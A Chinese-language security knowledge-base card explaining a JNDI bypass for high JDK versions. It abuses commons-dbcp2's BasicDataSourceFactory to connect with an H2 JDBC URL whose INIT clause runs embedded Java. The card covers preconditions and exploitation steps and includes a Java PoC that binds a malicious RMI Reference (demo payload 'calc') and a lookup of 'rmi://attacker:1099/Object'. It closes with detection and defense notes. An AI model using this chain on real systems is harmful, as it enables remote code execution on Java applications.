---
id: web-java-deser-jndi-dbcp2-basicdatasource-h2-init
title: JNDI 高版本本地工厂 commons-dbcp2 BasicDataSourceFactory：Reference 属性转 JDBC 连接触发 H2 INIT 编译执行
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-local-factory-commons-dbcp2-basicdatasource-h2-init
tags:
- java
- jndi
- rmi
- high-version
- local-factory
- dbcp
- jdbc
- h2
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1029
  verified_at: '2026-12-10T06:23:16+08:00'
  notes: 已对照原文与图34-42核对：BasicDataSourceFactory getObjectInstance校验javax.sql.DataSource、ALL_PROPERTY_NAMES→Properties、createDataSource、initialSize>0触发getLogWriter→createPoolableConnectionFactory→driver.connect、H2 init=CREATE TRIGGER弹计算器（图42，TriggerObject.load处NPE但命令已执行）均与原文一致；原文无受影响版本表述；PoC未在仓库环境执行。
url: /docs/web/java/deserialization/jndi/web-java-deser-jndi-dbcp2-basicdatasource-h2-init/
draft: false
kb_aliases:
- org.apache.commons.dbcp2.BasicDataSourceFactory
- commons-dbcp2 JNDI 本地工厂
- BasicDataSourceFactory H2 INIT
- JNDI 高版本 JDBC 绕过
- Reference 属性转 JDBC
- H2 CREATE TRIGGER INIT
---

## 一句话结论

JDK 高版本默认关闭远程 codebase 后，只要目标 classpath 有 commons-dbcp2，就可让 RMI/LDAP 返回的 `Reference` 把 `factoryClassName` 指向本地 `org.apache.commons.dbcp2.BasicDataSourceFactory`、`className` 设为 `javax.sql.DataSource`：工厂把 Reference 属性读成 `Properties` 并创建连接池，`initialSize>0` 时立即建连；把 `url` 换成带 `INIT` 的 H2 JDBC URL，H2 在连接初始化阶段编译并执行内嵌 Java 源码，完成命令执行。

## 原理

- 高版本 JNDI 的 `NamingManager.getObjectFactoryFromReference` 先在**本地 classpath** 按 `factoryClassName` 加载工厂（`helper.loadClass`），本地找不到且 `ref.getFactoryClassLocation()!=null` 才受 `trustURLCodebase` 限制。`factoryClassLocation` 留空即可完全走本地工厂，不依赖远程类加载。
- `BasicDataSourceFactory.getObjectInstance` 先校验 `ref.getClassName()` 必须等于 `javax.sql.DataSource`（否则返回 null），再按 `ALL_PROPERTY_NAMES` 把同名 `RefAddr` 内容写入 `Properties`，最后 `createDataSource(properties)`。
- `createDataSource` 配置完 `BasicDataSource` 后，若 `initialSize > 0` 会调用 `getLogWriter()` 提前触发连接池初始化：`getLogWriter → createDataSource → createPoolableConnectionFactory → validateConnectionFactory → connectionFactory.makeObject → DriverConnectionFactory.createConnection → driver.connect(connectionString, properties)`。
- 因此只要 classpath 有 H2 驱动，`url` 就是攻击者可控的 JDBC 串。H2 的 `INIT` 参数会在建立连接时把内嵌的 Java 源码编译成类并执行（文章 PoC 用 `MODE=MSSQLServer;init=CREATE TRIGGER ... AS $$ ... Runtime.getRuntime().exec(...) $$`，调试栈停在 H2 `TriggerObject.load`，计算器成功弹出）。
- 整条链不依赖反序列化数据（无 `javaSerializedData`），也不依赖远程 codebase：JNDI 只负责加载本地工厂，命令执行发生在 JDBC 驱动的 H2 `INIT` 处理中。

## 触发条件

- 存在用户可控的 JNDI `lookup`（RMI 或 LDAP）。
- 目标 JDK 为高版本（`com.sun.jndi.rmi/ldap.object.trustURLCodebase=false`），但本地工厂分支可用。
- 目标 classpath 含 commons-dbcp2（`org.apache.commons.dbcp2.BasicDataSourceFactory`）与 H2 驱动（`org.h2.Driver`），且 `ObjectFactoriesFilter` 未拦截该工厂。
- 攻击者可绑定/返回 `Reference`（RMI 用 `ReferenceWrapper`），受害者可达攻击者 JNDI 服务。
- JDK21 的 RMI 路径另有 `ObjectFactoriesFilter::checkRmiFilter`，只允许 `jdk.naming.rmi/com.sun.jndi.rmi.**` 前缀的工厂类，本卡描述在 JDK21 前或 LDAP 路径下成立。

## 利用步骤

1. 确认 JNDI 入口可达、目标 classpath 有 commons-dbcp2 与 H2。
2. 启动恶意 RMI Registry（或 LDAP 服务），构造 `Reference("javax.sql.DataSource","org.apache.commons.dbcp2.BasicDataSourceFactory",null)`（factoryClassLocation 为 null）。
3. 加入 RefAddr：`driverClassName=org.h2.Driver`、`url=<带 INIT 的 H2 URL>`、`username`、`password`、`initialSize=1`。
4. 绑定到名字（如 `Object`），诱导受害者 `InitialContext.lookup("rmi://attacker:1099/Object")`。
5. 工厂本地加载 → 创建 BasicDataSource → 立即建连 → H2 解析 INIT 执行命令。

## PoC

```java
import com.sun.jndi.rmi.registry.ReferenceWrapper;
import javax.naming.Reference;
import javax.naming.StringRefAddr;
import java.rmi.registry.LocateRegistry;
import java.rmi.registry.Registry;

public class jndibypass {
    public static void main(String[] args) throws Exception {
        Registry registry = LocateRegistry.createRegistry(1099);
        Reference ref = new Reference("javax.sql.DataSource",
                "org.apache.commons.dbcp2.BasicDataSourceFactory", null);
        String JDBC_URL = "jdbc:h2:mem:test;MODE=MSSQLServer;init=CREATE TRIGGER shell3 BEFORE SELECT ON\n" +
                "INFORMATION_SCHEMA.TABLES AS $$ void Unam4exp() throws Exception{" +
                "Runtime.getRuntime().exec(\"calc\")\\;}$$";
        ref.add(new StringRefAddr("driverClassName", "org.h2.Driver"));
        ref.add(new StringRefAddr("url", JDBC_URL));
        ref.add(new StringRefAddr("username", "root"));
        ref.add(new StringRefAddr("password", "password"));
        ref.add(new StringRefAddr("initialSize", "1"));
        registry.bind("Object", new ReferenceWrapper(ref));
    }
}
```

说明：原文在本地弹计算器验证成功（H2 `TriggerObject.load` 处有 NPE 但命令已执行）；PoC 未在本仓库环境执行。不同 H2 版本对 `INIT`/`CREATE TRIGGER` 语法支持不同，可用 `CREATE ALIAS` 形式替代。

## 变体与关联

- 工厂变体：能触发 JDBC 连接的本地工厂不止一个——`org.apache.commons.dbcp.BasicDataSourceFactory`、`org.apache.tomcat.dbcp.dbcp2.BasicDataSourceFactory`、`org.apache.tomcat.dbcp.dbcp.BasicDataSourceFactory`、`org.apache.tomcat.jdbc.pool.DataSourceFactory`、`com.alibaba.druid.pool.DruidDataSourceFactory`，按目标实际依赖选择。
- 驱动/载荷变体：H2 `INIT` 之外还可指向恶意 MySQL（`autoDeserialize`+`queryInterceptors` 反序列化）或其它驱动危险参数，见关联卡。
- 关联卡片：[[web-java-deserialization-jndi-tomcat-resourcefactory-jdbc-bypass]]（Tomcat ResourceFactory → tomcat-dbcp2 BasicDataSourceFactory + MySQL autoDeserialize）；[[web-java-deserialization-jndi-ldap-local-factory-h2-init-rce]]（tomcat-jdbc DataSourceFactory + H2 INIT）；[[web-java-deserialization-jndi-druid-datasource-factory-h2-init]]（Druid + H2 INIT）；[[web-java-deser-jndi-druid-initconnectionsqls-derby-jar-rce]]（Druid 的 initConnectionSqls 任意 SQL 通道）。
- 边界：`ObjectFactoriesFilter`（`jdk.jndi.object.factoriesFilter`）与 JDK21 RMI 的 `checkRmiFilter` 会拦截非 `jdk.naming.rmi/com.sun.jndi.rmi.**` 的本地工厂，需按目标版本确认。

## 检测与防御

- 防御：不要对不可信输入执行 JNDI lookup；必须使用时限制协议（禁 rmi/ldap）、配置 `jdk.jndi.object.factoriesFilter` 只允许业务所需工厂、升级 JDK 到启用 `checkRmiFilter` 的版本。
- 防御：移除不必要的 commons-dbcp2/H2 依赖；限制应用出网与 JDBC URL 的不可控来源。
- 检测：JNDI 流量中出现 `org.apache.commons.dbcp2.BasicDataSourceFactory`、`javax.sql.DataSource`；JVM 内 `driver.connect` 使用含 `INIT=` 的 H2 URL；H2 `TriggerObject`/`CREATE ALIAS` 编译行为与异常栈。
